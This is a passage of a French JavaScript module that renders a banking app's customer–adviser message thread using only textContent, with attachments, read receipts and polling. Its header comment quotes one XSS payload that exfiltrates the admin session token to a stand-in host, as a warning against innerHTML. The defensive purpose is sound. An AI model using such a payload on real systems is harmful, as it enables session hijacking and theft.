/* =============================================================================
   OpenBanking — MESSAGERIE : MOTEUR DE RENDU PARTAGÉ
   -----------------------------------------------------------------------------
   Le fil de discussion s'affiche à DEUX endroits — l'espace client
   (/app/messages.html) et le back-office (/admin/messages.html) — et il doit
   s'y afficher de la MÊME façon. D'où ce module unique : une seule fonction
   construit les bulles, une seule décide de l'auto-défilement, une seule
   fabrique le sondage. Deux copies auraient divergé, et c'est exactement du
   côté où la copie aurait dérivé — l'écran de l'administrateur — que se joue
   le risque d'injection.

   ═════════════════════════════════════════════════════════════════════════════
   RÈGLE CARDINALE : LE CORPS D'UN MESSAGE EST DU TEXTE, JAMAIS DU BALISAGE
   ═════════════════════════════════════════════════════════════════════════════
   Un message est ÉCRIT PAR UN UTILISATEUR et LU PAR UN ADMINISTRATEUR. Si le
   back-office l'insérait avec innerHTML, un client écrivant

       <img src=x onerror="fetch('//ailleurs/'+localStorage.ek_admin_token)">

   volerait le jeton de session de la banque au moment même où le conseiller
   ouvre la conversation — sans un clic, sans un signe.

   Ce fichier N'ÉCRIT JAMAIS DANS innerHTML. Tout passe par createElement +
   textContent + createTextNode. Deux corollaires qu'il ne faut pas défaire :

   1. AUCUNE MISE EN FORME AUTOMATIQUE. Pas de détection d'URL transformée en
      <a>, pas de *gras*, pas d'émoticônes remplacées par des images. Chacune
      de ces « améliorations » consiste à reconstruire du HTML à partir du
      texte de l'utilisateur — c'est-à-dire à rouvrir la porte que
      textContent vient de fermer.
   2. LES RETOURS À LA LIGNE SONT RENDUS PAR LE CSS, pas par des <br> :
      `white-space: pre-wrap` (messagerie.css §5). Le texte reste un seul nœud
      texte, indivisible et inerte.

   Les icônes SVG posées ici viennent de shared/icons.js — constantes écrites
   dans le code, jamais de donnée d'API : elles sont hors de ce périmètre.

   3. LE NOM D'UNE PIÈCE JOINTE EST DU TEXTE D'UTILISATEUR, AU MÊME TITRE QUE
      LE CORPS. Le serveur le nettoie (bidirectionnel, contrôles) et lui recolle
      l'extension RÉELLE prouvée par les octets, mais il reste écrit par un
      humain et lu par un conseiller : il descend en textContent, jamais dans un
      innerHTML, jamais dans un `href` fabriqué, jamais dans un `a.download`.
      Le téléchargement passe par fetch + blob, et c'est le SERVEUR qui nomme le
      fichier écrit sur le poste (Content-Disposition).

   ═════════════════════════════════════════════════════════════════════════════
   AUTONOMIE
   ═════════════════════════════════════════════════════════════════════════════
   Ce module ne dépend NI de client-app/app.js NI de admin-panel/app.js : ils
   déclarent tous deux `api()`, `formatDate()`, `showMsg()` au même nom mais
   pas au même comportement. Il peut donc être chargé avant ou après eux, dans
   n'importe quel ordre. Les appels réseau restent la responsabilité de la
   page, qui utilise SON api() — donc SON jeton et SA politique de 401.
   ============================================================================= */
(function (window, document) {
  "use strict";

  if (window.EKMessagerie) return;

  /* Plafond de saisie côté écran. Le serveur a le sien, qui fait foi : si le
     nôtre est plus large, l'envoi part et revient en erreur affichée — pas
     de perte de texte. Il n'est ici que pour prévenir AVANT d'envoyer. */
  var MAX_CARACTERES = 4000;

  /* Fenêtre de tolérance pour « le lecteur est en bas du fil ». 60px : la
     hauteur d'une ligne de bulle, assez pour absorber les arrondis de
     scrollHeight sans capturer un lecteur réellement remonté. */
  var COLLE_PX = 60;

  /* ==========================================================================
     1. NORMALISATION — une seule forme de message pour les deux écrans
     ========================================================================== */

  /* ⚠️ `corps` en premier : c'est le nom servi par backend/src/routes/messages.ts
     (vueMessage). Les autres écritures sont un filet pour un remaniement, pas
     une hésitation sur le contrat. */
  function locale() {
    return window.EKSite && window.EKSite.locale ? window.EKSite.locale() : "fr-FR";
  }

  function texteDe(m) {
    var candidats = [m.corps, m.body, m.texte, m.content, m.message, m.text];
    for (var i = 0; i < candidats.length; i++) {
      if (typeof candidats[i] === "string") return candidats[i];
    }
    return "";
  }

  function dateDe(m) {
    return m.envoyeAt || m.createdAt || m.created_at || m.date || m.envoyeLe || m.sentAt || null;
  }

  /**
   * NUMÉRO D'ORDRE DANS LE FIL (1, 2, 3…), attribué par le serveur.
   *
   * C'est LE curseur du sondage, et ce n'est ni l'identifiant ni la date :
   * un uuid v4 n'est pas ordonné, et deux messages écrits dans la même
   * milliseconde seraient départagés au hasard par `createdAt` — le sondage en
   * sauterait un, qui n'apparaîtrait jamais à l'écran. Voir l'en-tête du modèle
   * Message dans backend/prisma/schema.prisma, qui pose la même règle.
   */
  function seqDe(m) {
    var v = m.seq;
    if (v === undefined || v === null || v === "") return null;
    var n = Number(v);
    return isFinite(n) ? n : null;
  }

  /**
   * De quel CÔTÉ vient ce message : "CLIENT" (le titulaire) ou "ADMIN" (la
   * banque) ? Le serveur peut l'exprimer de plusieurs façons ; on les accepte
   * toutes plutôt que de parier sur une seule. En dernier recours, la présence
   * d'un identifiant d'administrateur tranche.
   *
   * Cette tolérance est un FILET, pas un plan : la forme réelle est celle des
   * routes de backend/src/routes/, et c'est elle qui doit guider les évolutions.
   */
  function coteDe(m) {
    if (typeof m.fromClient === "boolean") return m.fromClient ? "CLIENT" : "ADMIN";
    if (typeof m.deLaBanque === "boolean") return m.deLaBanque ? "ADMIN" : "CLIENT";
    if (typeof m.isAdmin === "boolean") return m.isAdmin ? "ADMIN" : "CLIENT";

    var brut = m.sender || m.auteur || m.expediteur || m.from || m.direction || m.role || m.senderType;
    var v = String(brut === undefined || brut === null ? "" : brut).toUpperCase();
    if (v) {
      if (v.indexOf("ADMIN") >= 0 || v.indexOf("BANQUE") >= 0 || v.indexOf("BANK") >= 0 ||
          v.indexOf("CONSEILL") >= 0 || v.indexOf("AGENT") >= 0 || v === "OUT" || v === "SORTANT") {
        return "ADMIN";
      }
      if (v.indexOf("CLIENT") >= 0 || v.indexOf("USER") >= 0 || v.indexOf("TITULAIRE") >= 0 ||
          v === "IN" || v === "ENTRANT") {
        return "CLIENT";
      }
    }

    if (m.adminId || m.adminUserId) return "ADMIN";
    return "CLIENT";
  }

  /* Nom d'auteur éventuellement fourni par le serveur. Purement décoratif :
     il est posé en textContent comme le reste. */
  function auteurDe(m) {
    var n = m.authorName || m.auteurNom || m.senderName || m.adminName;
    return typeof n === "string" && n.trim() ? n.trim() : null;
  }

  /**
   * PIÈCE JOINTE d'un message, ou null.
   *
   * Forme servie par backend/src/routes/messages.ts (vueMessage) :
   *   { nom, type, octets, disponible, supprimeeAt }
   *
   * `disponible: false` n'est PAS un cas d'erreur à masquer : la banque a
   * effacé le fichier du serveur (c'est le seul chemin d'effacement du modèle),
   * et la mention DOIT rester à l'écran. Faire disparaître la ligne ferait
   * disparaître la preuve qu'un document a été échangé — exactement ce que le
   * choix « on efface le fichier, pas le message » cherche à éviter.
   */
  function pieceDe(m) {
    var p = m.piece || m.pieceJointe || m.attachment;
    if (!p || typeof p !== "object") return null;
    var nom = typeof p.nom === "string" ? p.nom : typeof p.name === "string" ? p.name : "";
    if (!nom) return null;
    return {
      nom: nom,
      type: typeof p.type === "string" ? p.type : null,
      octets: Number(p.octets || p.taille || p.sizeBytes || 0) || 0,
      /* Absent = disponible : un serveur qui ne dit rien n'a rien effacé. */
      disponible: p.disponible === false ? false : true,
      supprimeeAt: p.supprimeeAt || p.supprimeeLe || null,
    };
  }

  /** Poids lisible. Jamais de fraction sous le mégaoctet : « 812 Ko » suffit. */
  function poids(octets) {
    var n = Number(octets) || 0;
    if (n <= 0) return "";
    if (n < 1024) return n + " o";
    if (n < 1024 * 1024) return Math.round(n / 1024) + " Ko";
    return (n / 1024 / 1024).toFixed(1).replace(".", ",") + " Mo";
  }

  /** Nom de format lisible, déduit du type CANONIQUE écrit par le serveur. */
  function formatLisible(type) {
    if (type === "application/pdf") return "PDF";
    if (type === "image/jpeg") return "Image JPEG";
    if (type === "image/png") return "Image PNG";
    return "Document";
  }

  /**
   * Clé de dédoublonnage. Un identifiant quand il existe ; sinon une empreinte
   * (côté + date + texte) — sans quoi un sondage qui renverrait deux fois la
   * même fenêtre empilerait les doublons dans le fil.
   */
  function cleDe(m) {
    if (m.id !== undefined && m.id !== null && m.id !== "") return "id:" + String(m.id);
    /* Le nom de la pièce entre dans l'empreinte : un message qui ne porte QU'un
       fichier a un texte vide, et deux envois de ce genre dans la même
       milliseconde auraient partagé la même clé — donc un seul serait affiché. */
    return (
      "x:" + m.cote + "|" + String(m.date || "") + "|" + m.texte.slice(0, 120) +
      "|" + (m.piece ? m.piece.nom : "")
    );
  }

  function normaliser(brut, monCote) {
    if (!brut || typeof brut !== "object") return null;
    var cote = coteDe(brut);
    var m = {
      id: brut.id === undefined || brut.id === null ? null : String(brut.id),
      seq: seqDe(brut),
      texte: texteDe(brut),
      cote: cote,
      camp: cote === monCote ? "moi" : "eux",
      auteur: auteurDe(brut),
      date: dateDe(brut),
      lu: brut.luAt || brut.readAt || brut.luLe || null,
      piece: pieceDe(brut),
    };
    m.cle = cleDe(m);
    return m;
  }

  /**
   * Extrait le tableau de messages d'une charge utile, qu'elle soit le tableau
   * lui-même ou un objet qui l'enveloppe. Ne devine rien d'autre : si aucune
   * de ces formes ne correspond, on renvoie un tableau vide — un fil vide vaut
   * mieux qu'une exception dans une page de banque.
   */
  function extraireListe(charge) {
    if (Array.isArray(charge)) return charge;
    if (!charge || typeof charge !== "object") return [];
    var cles = ["messages", "conversations", "items", "data", "resultats", "results"];
    for (var i = 0; i < cles.length; i++) {
      if (Array.isArray(charge[cles[i]])) return charge[cles[i]];
    }
    return [];
  }

  /* ==========================================================================
     2. DATES
     ========================================================================== */

  function d(iso) {
    var v = new Date(iso);
    return isNaN(v.getTime()) ? null : v;
  }

  function heure(iso) {
    var v = d(iso);
    if (!v) return "";
    return v.toLocaleTimeString(locale(), { hour: "2-digit", minute: "2-digit" });
  }

  function horodatageComplet(iso) {
    var v = d(iso);
    if (!v) return "";
    return v.toLocaleString(locale(), { dateStyle: "full", timeStyle: "short" });
  }

  function cleJour(iso) {
    var v = d(iso);
    if (!v) return "";
    /* Composée à la main plutôt que par toISOString() : celui-ci bascule en
       UTC et ferait changer de journée tous les messages du soir. */
    return v.getFullYear() + "-" + (v.getMonth() + 1) + "-" + v.getDate();
  }

  /** « Aujourd'hui », « Hier », sinon la date en toutes lettres. */
  function libelleJour(iso) {
    var v = d(iso);
    if (!v) return "";
    var aujourdhui = new Date();
    var hier = new Date();
    hier.setDate(hier.getDate() - 1);
    if (cleJour(iso) === cleJour(aujourdhui)) return "Aujourd'hui";
    if (cleJour(iso) === cleJour(hier)) return "Hier";
    return v.toLocaleDateString(locale(), { weekday: "long", day: "numeric", month: "long", year: "numeric" });
  }

  /** Deux messages assez rapprochés pour former un bloc (5 min). Sans date
   *  exploitable des deux côtés, on ne groupe PAS : mieux vaut une étiquette
   *  de trop qu'un message attribué au mauvais auteur par un raccourci. */
  function ecartCourt(a, b) {
    var da = d(a);
    var db = d(b);
    if (!da || !db) return false;
    return Math.abs(db.getTime() - da.getTime()) < 5 * 60 * 1000;
  }

  /** Date courte pour la liste des conversations : « 14:32 » ou « 12/07 ». */
  function dateCourte(iso) {
    var v = d(iso);
    if (!v) return "";
    if (cleJour(iso) === cleJour(new Date())) return heure(iso);
    return v.toLocaleDateString(locale(), { day: "2-digit", month: "2-digit" });
  }

  /* ==========================================================================
     3. PETITS OUTILS DOM
     ========================================================================== */

  function el(tag, classe, texte) {
    var node = document.createElement(tag);
    if (classe) node.className = classe;
    if (texte !== undefined && texte !== null) node.textContent = String(texte);
    return node;
  }

  function vider(node) {
    while (node && node.firstChild) node.removeChild(node.firstChild);
  }

  /** Deux initiales pour l'avatar de la liste des conversations. */
  function initiales(nom) {
    var mots = String(nom || "").trim().split(/\s+/).filter(Boolean);
    if (!mots.length) return "?";
    if (mots.length === 1) return mots[0].slice(0, 2).toUpperCase();
    return (mots[0][0] + mots[mots.length - 1][0]).toUpperCase();
  }

  /** Icône de shared/icons.js, ou rien si le module n'est pas chargé. */
  function icone(nom, taille) {
    if (!window.EKIcons || !window.EKIcons.has || !window.EKIcons.has(nom)) return null;
    try { return window.EKIcons.node(nom, { size: taille || 18 }); } catch (e) { return null; }
  }

  /**
   * Le champ de saisie grandit avec le texte, puis défile. `max-height` est
   * posé par le CSS : on ne fait qu'aligner la hauteur sur le contenu.
   */
  function autoTaille(textarea) {
    if (!textarea) return;
    var ajuster = function () {
      textarea.style.height = "auto";
      textarea.style.height = Math.min(textarea.scrollHeight, 190) + "px";
    };
    textarea.addEventListener("input", ajuster);
    ajuster();
    return ajuster;
  }

  /* ==========================================================================
     4. LE FIL
     ========================================================================== */

  /**
   * Construit et pilote un fil de discussion.
   *
   * @param {HTMLElement} boite    conteneur .ek-fil-boite (position: relative)
   * @param {Object} options
   *        monCote    "CLIENT" ou "ADMIN" — de quel côté est CET écran
   *        libelleMoi étiquette des bulles envoyées (« Vous »)
   *        libelleEux étiquette des bulles reçues (« Votre conseiller »)
   *        autonome   true : le fil porte sa propre hauteur (espace client)
   */
  function creerFil(boite, options) {
    var opt = options || {};
    var monCote = opt.monCote === "ADMIN" ? "ADMIN" : "CLIENT";
    var libelleMoi = opt.libelleMoi || "Vous";
    var libelleEux = opt.libelleEux || "Votre conseiller";

    var fil = el("div", "ek-fil" + (opt.autonome ? " ek-fil--autonome" : ""));
    /* role="log" + aria-live : un lecteur d'écran annonce les messages qui
       ARRIVENT sans que le lecteur perde sa place. On ne l'arme qu'après le
       premier rendu, sinon les cinquante messages d'historique seraient lus
       d'affilée à l'ouverture de la page. */
    fil.setAttribute("role", "log");
    fil.setAttribute("aria-live", "off");
    fil.setAttribute("aria-relevant", "additions");
    fil.setAttribute("aria-label", opt.libelleFil || "Conversation");
    /* Un conteneur qui défile doit être atteignable au clavier (WCAG 2.1.1). */
    fil.setAttribute("tabindex", "0");

    var pile = el("div", "ek-fil-pile");
    fil.appendChild(pile);

    var neuf = el("button", "ek-fil-neuf", "Nouveaux messages ↓");
    neuf.type = "button";
    neuf.hidden = true;

    vider(boite);
    boite.className = "ek-fil-boite";
    boite.appendChild(fil);
    boite.appendChild(neuf);

    var vues = Object.create(null);   // clé → true
    var ordre = [];                   // messages normalisés, dans l'ordre
    var dernierJour = null;
    var dernierPose = null;           // dernier message RENDU (groupement)
    /* Dernière relève connue du destinataire, servie par la conversation à
       chaque tour de sondage. Voir marquerLuJusqua(). */
    var luJusqua = null;
    var arme = false;                 // aria-live armé ?
    /* Un texte d'attente, un état vide ou un message d'erreur occupe la pile.
       Il doit disparaître dès qu'un vrai message arrive — sinon « Chargement
       de votre conversation… » reste écrit au-dessus des bulles. */
    var placeholder = false;

    function estEnBas() {
      return fil.scrollHeight - fil.scrollTop - fil.clientHeight <= COLLE_PX;
    }

    function defilerEnBas(doux) {
      /* `scrollTop = scrollHeight` plutôt que scrollIntoView : celui-ci fait
         aussi défiler la PAGE, et sur téléphone la barre de navigation
         disparaîtrait à chaque message reçu. */
      if (doux && typeof fil.scrollTo === "function") {
        try { fil.scrollTo({ top: fil.scrollHeight, behavior: "smooth" }); return; } catch (e) { /* repli */ }
      }
      fil.scrollTop = fil.scrollHeight;
    }

    function masquerNeuf() { neuf.hidden = true; }
    neuf.addEventListener("click", function () { masquerNeuf(); defilerEnBas(true); });
    fil.addEventListener("scroll", function () { if (estEnBas()) masquerNeuf(); });

    /* ---------------------------------------------------------------------
       PIÈCE JOINTE D'UNE BULLE

       Un vrai <button> et non un <a> : le fichier n'est pas à une URL qu'un
       lien pourrait suivre. Il est servi par une route AUTHENTIFIÉE, donc par
       fetch + en-tête Authorization + blob (voir telecharger(), §8) — un
       <a href> ne sait pas porter d'en-tête, et mettre le jeton dans l'URL
       est exactement ce que ce dépôt s'interdit (il l'a déjà payé une fois :
       un jeton en paramètre s'était retrouvé en clair dans les journaux).

       ⚠️ `piece.nom` EST DU TEXTE D'UTILISATEUR : el() le pose en textContent.
       --------------------------------------------------------------------- */
    function pieceJointe(m) {
      var p = m.piece;
      var indisponible = !p.disponible;

      /* Effacée par la banque : une MENTION, pas un bouton. Cliquer ne mènerait
         qu'à un 410 ; et la faire disparaître effacerait la preuve qu'un
         document a circulé — or c'est tout l'intérêt d'avoir effacé le fichier
         SANS effacer le message. */
      var node = el(indisponible ? "div" : "button", "ek-piece" + (indisponible ? " ek-piece--partie" : ""));
      if (!indisponible) node.type = "button";

      var rond = el("span", "ek-piece-icone");
      var svg = icone(indisponible ? "trash" : p.type === "application/pdf" ? "document" : "eye", 18);
      if (svg) rond.appendChild(svg);
      node.appendChild(rond);

      var corps = el("div", "ek-piece-corps");
      var nomNode = el("span", "ek-piece-nom", p.nom);
      /* ⚠️ LE NOM COMPLET AU SURVOL, comme la ligne secondaire juste en
         dessous. La colonne de texte descend à 87 px dans le fil du
         back-office sur téléphone : « attestation.pdf » s'y affichait
         « attestation.p… », donc SANS SON EXTENSION — celle-là même que le
         serveur recalcule à partir des octets réels pour que l'écran ne mente
         pas au conseiller. Le nom complet n'existait alors que dans
         l'`aria-label` du bouton : inatteignable à la souris, et deux pièces
         différentes pouvaient porter le même libellé visible.
         `title` est une PROPRIÉTÉ, pas du HTML : le nom, écrit par un
         utilisateur, n'est jamais interprété (règle d'injection, §1). Il est
         déjà normalisé côté serveur (lib/privateFiles.js). */
      nomNode.title = p.nom;
      corps.appendChild(nomNode);
      var meta = [];
      if (indisponible) {
        meta.push(
          p.supprimeeAt
            ? "Supprimée par la banque le " + horodatageComplet(p.supprimeeAt)
            : "Supprimée par la banque"
        );
      } else {
        meta.push(formatLisible(p.type));
        if (p.octets) meta.push(poids(p.octets));
        meta.push("Ouvrir");
      }
      var metaNode = el("span", "ek-piece-meta", meta.join(" · "));
      /* La ligne est tronquée à l'écran (une seule ligne, ellipse) : le titre
         rend la phrase entière au survol. C'est le cas d'une pièce effacée,
         dont la mention porte une date longue — « Supprimée par la banque le
         dimanche 10 août 2026 à 21:32 » ne tient sur aucun téléphone. */
      metaNode.title = meta.join(" · ");
      corps.appendChild(metaNode);
      node.appendChild(corps);

      if (!indisponible) {
        var fleche = el("span", "ek-piece-action");
        var dl = icone("download", 17);
        if (dl) fleche.appendChild(dl);
        node.appendChild(fleche);

        node.setAttribute("aria-label", "Télécharger la pièce jointe " + p.nom + ", " + formatLisible(p.type));
        node.addEventListener("click", function () {
          if (typeof opt.surPiece !== "function" || node.disabled) return;
          var libelle = corps.querySelector(".ek-piece-meta");
          var avant = libelle.textContent;
          node.disabled = true;
          libelle.textContent = "Ouverture…";
          var rendre = function () {
            node.disabled = false;
            libelle.textContent = avant;
          };
          var r;
          try { r = opt.surPiece(m); } catch (e) { rendre(); return; }
          if (r && typeof r.then === "function") r.then(rendre, rendre);
          else rendre();
        });
      }

      /* ── SECONDE COMMANDE : EFFACER LE FICHIER (back-office seulement) ────
         Elle vit dans un CONTENEUR à côté de la pastille, jamais dedans : un
         <button> ne peut pas en contenir un autre, et l'imbriquer produirait
         un balisage invalide dont le clic serait ambigu — c'est le genre de
         détail qui fait supprimer un fichier au lieu de l'ouvrir.
         Le conteneur n'est créé que si l'écran fournit la commande : l'espace
         client, lui, n'a rien à effacer. */
      if (!indisponible && typeof opt.surSupprimerPiece === "function") {
        var bloc = el("div", "ek-piece-bloc");
        bloc.appendChild(node);
        var jeter = el("button", "ek-piece-supprimer");
        jeter.type = "button";
        jeter.setAttribute("aria-label", "Supprimer du serveur la pièce jointe " + p.nom);
        jeter.title = "Supprimer ce fichier du serveur (le message est conservé)";
        var poubelle = icone("trash", 16);
        if (poubelle) jeter.appendChild(poubelle);
        else jeter.textContent = "Supprimer";
        jeter.addEventListener("click", function () {
          if (jeter.disabled) return;
          jeter.disabled = true;
          var rendre = function () { jeter.disabled = false; };
          var r;
          try { r = opt.surSupprimerPiece(m); } catch (e) { rendre(); return; }
          if (r && typeof r.then === "function") r.then(rendre, rendre);
          else rendre();
        });
        bloc.appendChild(jeter);
        return bloc;
      }

      return node;
    }

    /* ---------------------------------------------------------------------
       Construction d'UNE bulle. Tout est textContent : le corps du message
       ne peut pas devenir du balisage. Voir l'en-tête du fichier.

       @param precedent  message posé juste avant, ou null en tête de journée.
                         Sert au GROUPEMENT : deux messages du même côté, à
                         moins de cinq minutes d'écart, forment un bloc et ne
                         répètent pas le nom de leur auteur. Une conversation
                         de banque contient beaucoup de messages courts d'affilée
                         (« bien reçu », « je regarde ») : sans groupement,
                         l'étiquette en capitales pèse plus que le texte.
       --------------------------------------------------------------------- */
    function bulle(m, precedent) {
      var qui = m.auteur || (m.camp === "moi" ? libelleMoi : libelleEux);
      var suite =
        !!precedent &&
        !m.enCours &&
        !precedent.enCours &&
        precedent.camp === m.camp &&
        (precedent.auteur || null) === (m.auteur || null) &&
        ecartCourt(precedent.date, m.date);

      var node = el("div", "ek-bulle ek-bulle--" + m.camp + (suite ? " ek-bulle--suite" : ""));
      if (m.enCours) node.classList.add("ek-bulle--envoi");

      if (!suite) {
        var auteurNode = el("span", "ek-bulle-auteur", qui);
        /* Étiquette DÉDUITE (le serveur n'a pas nommé l'auteur : c'est le cas de
           tous les messages du titulaire). Elle est marquée pour que
           renommerEux() puisse la corriger quand le nom du client arrive — sans
           jamais toucher aux noms de conseillers, eux, réellement fournis. */
        if (!m.auteur) auteurNode.setAttribute("data-auteur-deduit", "1");
        node.appendChild(auteurNode);
      }

      /* LE point sensible du projet : createElement + textContent.
         `white-space: pre-wrap` (messagerie.css) rend les retours à la ligne
         sans qu'un seul <br> soit fabriqué.
         Le paragraphe n'est posé QUE s'il y a du texte : un message qui ne
         porte qu'un fichier laisserait sinon une ligne vide au-dessus de lui. */
      if (m.texte) {
        var corps = el("p", "ek-bulle-texte", m.texte);
        corps.setAttribute("data-traduire", "non"); // écrit par une personne
        node.appendChild(corps);
      }

      if (m.piece) node.appendChild(pieceJointe(m));

      var pied = el("div", "ek-bulle-pied");
      var heureNode = el("span", "ek-bulle-heure", m.enCours ? "Envoi…" : heure(m.date));
      if (m.date) heureNode.title = horodatageComplet(m.date);
      pied.appendChild(heureNode);

      /* ── ACCUSÉ DE LECTURE — CE QU'IL DIT, ET CE QU'IL NE DIT PAS ────────
         Marque posée UNIQUEMENT quand le serveur affirme que le destinataire a
         relevé le message. Rien n'est affiché dans le cas contraire : le
         sondage ne demande que « la suite » (?apres=), il ne rafraîchit donc
         pas le `luAt` des bulles déjà à l'écran, et une mention « non lu » y
         serait périmée en permanence.

         La règle est la même que celle du chapô de client-app/messages.html :
         SOUS-DIRE EST SANS DANGER, SUR-DIRE EST LE DÉFAUT. Une bulle peut
         rester sans marque alors qu'elle vient d'être lue ; aucune ne portera
         « Lu » sans que ce soit vrai. marquerLuJusqua() (plus bas) rattrape
         l'écart à chaque tour de sondage, SANS UNE REQUÊTE DE PLUS. */
      if (m.camp === "moi" && !m.enCours) {
        var etat = el("span", "ek-bulle-etat");
        etat.setAttribute("data-lu", m.lu ? "1" : "0");
        // Sa propre date d'envoi : appliquerLu() la compare à la relève du
        // destinataire, bulle par bulle, sans dépendre d'un rang d'affichage.
        etat.setAttribute("data-envoye", m.date ? String(m.date) : "");
        poserEtatLu(etat, !!m.lu, m.lu);
        pied.appendChild(etat);
      }
      node.appendChild(pied);

      /* Le lecteur d'écran doit savoir QUI parle, QUAND, et si un document est
         joint — sans lire une étiquette en capitales ni une heure hors contexte. */
      node.setAttribute(
        "aria-label",
        qui + ", " + (m.date ? horodatageComplet(m.date) : "en cours d'envoi") +
          (m.piece ? ", avec la pièce jointe " + m.piece.nom : "")
      );
      return node;
    }

    /** « Lu » (double coche) ou « Envoyé » (coche simple). */
    function poserEtatLu(node, lu, quand) {
      vider(node);
      var svg = icone(lu ? "check-double" : "check", 14);
      if (svg) node.appendChild(svg);
      node.appendChild(el("span", "ek-bulle-etat-mot", lu ? "Lu" : "Envoyé"));
      node.title = lu && quand ? "Lu le " + horodatageComplet(quand) : "Remis à votre destinataire";
    }

    function separateurJour(iso) {
      var s = el("div", "ek-jour", libelleJour(iso));
      s.setAttribute("role", "separator");
      return s;
    }

    /** Retire l'attente / l'état vide / l'erreur avant la première bulle. */
    function nettoyerPlaceholder() {
      if (!placeholder) return;
      vider(pile);
      dernierJour = null;
      dernierPose = null;
      placeholder = false;
    }

    function poser(m) {
      var jour = cleJour(m.date);
      var precedent = dernierPose;
      if (jour && jour !== dernierJour) {
        pile.appendChild(separateurJour(m.date));
        dernierJour = jour;
        /* Un séparateur de journée ROMPT le bloc : le premier message d'un
           jour affiche toujours son auteur, sinon il paraît continuer une
           conversation de la veille. */
        precedent = null;
      }
      var node = bulle(m, precedent);
      pile.appendChild(node);
      dernierPose = m;
      return node;
    }

    /* Ordre du fil : le NUMÉRO D'ORDRE d'abord, la date seulement à défaut.
       Deux messages écrits dans la même milliseconde ne sont départagés que
       par l'entier — voir seqDe() plus haut. */
    function comparer(a, b) {
      if (a.seq !== null && b.seq !== null) return a.seq - b.seq;
      var ta = a.date ? new Date(a.date).getTime() : 0;
      var tb = b.date ? new Date(b.date).getTime() : 0;
      return ta - tb;
    }

    /**
     * Redessine la pile entière depuis `ordre`.
     *
     * Nécessaire quand des messages s'insèrent AVANT ceux déjà affichés
     * (« charger les plus anciens ») : les séparateurs de journée doivent être
     * recalculés, et un simple insertBefore en laisserait de faux au milieu.
     *
     * `aria-live` est coupé le temps du redessin : sans cela, recharger
     * l'historique ferait relire à voix haute toute la conversation.
     */
    function rendreTout(ancrerEnHaut) {
      var hauteurAvant = fil.scrollHeight;
      var topAvant = fil.scrollTop;
      var etat = fil.getAttribute("aria-live");
      fil.setAttribute("aria-live", "off");

      vider(pile);
      dernierJour = null;
      dernierPose = null;
      placeholder = false;
      for (var i = 0; i < ordre.length; i++) poser(ordre[i]);
      appliquerLu();

      if (ancrerEnHaut) {
        /* Le contenu a grandi PAR LE HAUT : on décale d'autant pour que le
           message que le lecteur regardait reste exactement sous ses yeux. */
        fil.scrollTop = topAvant + (fil.scrollHeight - hauteurAvant);
      }

      if (arme) {
        window.setTimeout(function () { fil.setAttribute("aria-live", etat || "polite"); }, 200);
      }
    }

    /* ---------------------------------------------------------------------
       ACCUSÉS DE LECTURE — MIS À JOUR SANS UNE SEULE REQUÊTE DE PLUS

       Le sondage ne demande que « la suite » (?apres=<seq>) : le `luAt` des
       bulles DÉJÀ affichées n'y revient jamais, et elles resteraient marquées
       « Envoyé » pour toujours — y compris longtemps après avoir été lues.

       Mais chaque réponse, incrémentale comprise, porte l'état de la
       CONVERSATION, et celui-ci contient la dernière relève du destinataire
       (`luParLaBanqueAt` côté client, `luParLeClientAt` côté back-office).
       C'est un instant : tout ce que j'ai envoyé AVANT lui a été relevé. Une
       comparaison de dates suffit donc, sur des données déjà reçues.

       La marque ne RECULE jamais : lire est un fait acquis, et une relève est
       remise à zéro de façon autoritaire côté serveur — on ne rejoue pas ce
       compteur à la baisse dans l'affichage.
       --------------------------------------------------------------------- */
    function appliquerLu() {
      if (!luJusqua) return;
      var limite = d(luJusqua);
      if (!limite) return;
      /* Chaque marque porte SA PROPRE date d'envoi (`data-envoye`, posée à la
         construction). Ne PAS la rechercher par l'index dans `ordre` : celui-ci
         contient les deux camps, la sélection n'en contient qu'un — les rangs
         ne coïncident pas, et une bulle serait marquée « Lu » d'après la date
         d'une autre. */
      var etats = pile.querySelectorAll('.ek-bulle--moi .ek-bulle-etat[data-lu="0"]');
      for (var i = 0; i < etats.length; i++) {
        var node = etats[i];
        var envoye = d(node.getAttribute("data-envoye"));
        if (!envoye || envoye.getTime() > limite.getTime()) continue;
        node.setAttribute("data-lu", "1");
        poserEtatLu(node, true, luJusqua);
      }
    }

    /* ---------------------------------------------------------------------
       API publique du fil
       --------------------------------------------------------------------- */

    return {
      element: fil,

      /** Vide entièrement le fil (changement de conversation côté admin). */
      reinitialiser: function () {
        vider(pile);
        vues = Object.create(null);
        ordre = [];
        dernierJour = null;
        dernierPose = null;
        luJusqua = null;
        arme = false;
        placeholder = false;
        fil.setAttribute("aria-live", "off");
        masquerNeuf();
      },

      /**
       * « Le destinataire a relevé sa messagerie jusqu'ici. »
       *
       * @param {string} iso  conversation.luParLaBanqueAt (espace client) ou
       *                      conversation.luParLeClientAt (back-office).
       * Aucune requête : cette valeur arrive déjà dans chaque réponse de fil.
       */
      marquerLuJusqua: function (iso) {
        if (!iso) return;
        var v = d(iso);
        var actuel = d(luJusqua);
        if (!v || (actuel && v.getTime() <= actuel.getTime())) return;
        luJusqua = iso;
        appliquerLu();
      },

      /**
       * Ajoute des messages. Les doublons sont ignorés — le sondage peut donc
       * renvoyer une fenêtre qui chevauche sans rien empiler deux fois.
       * @returns {number} nombre de messages réellement ajoutés
       */
      ajouter: function (bruts) {
        var liste = extraireListe(bruts);
        if (!liste.length) return 0;

        var colle = estEnBas();
        var ajoutes = 0;
        var deMoi = false;
        var premiereFournee = ordre.length === 0;

        /* Tri défensif : le fil est chronologique même si le serveur
           renvoyait un ordre décroissant (c'est le cas des notifications). */
        var normalises = [];
        for (var i = 0; i < liste.length; i++) {
          var m = normaliser(liste[i], monCote);
          if (!m) continue;
          if (vues[m.cle]) continue;
          normalises.push(m);
        }
        normalises.sort(comparer);
        if (!normalises.length) return 0;

        /* Un message qui se place AVANT le dernier affiché (rattrapage après
           une coupure réseau, réponse d'un autre onglet…) ne peut pas être
           simplement empilé : il fausserait l'ordre ET les séparateurs de
           journée. Ce cas rare passe par un redessin complet, le cas courant
           — la suite du fil — reste un simple ajout. */
        var dernierAffiche = ordre.length ? ordre[ordre.length - 1] : null;
        var desordre = dernierAffiche && comparer(normalises[0], dernierAffiche) < 0;

        for (var j = 0; j < normalises.length; j++) {
          var msg = normalises[j];
          if (vues[msg.cle]) continue;
          if (!desordre) nettoyerPlaceholder();
          vues[msg.cle] = true;
          ordre.push(msg);
          if (!desordre) poser(msg);
          ajoutes += 1;
          if (msg.camp === "moi") deMoi = true;
        }

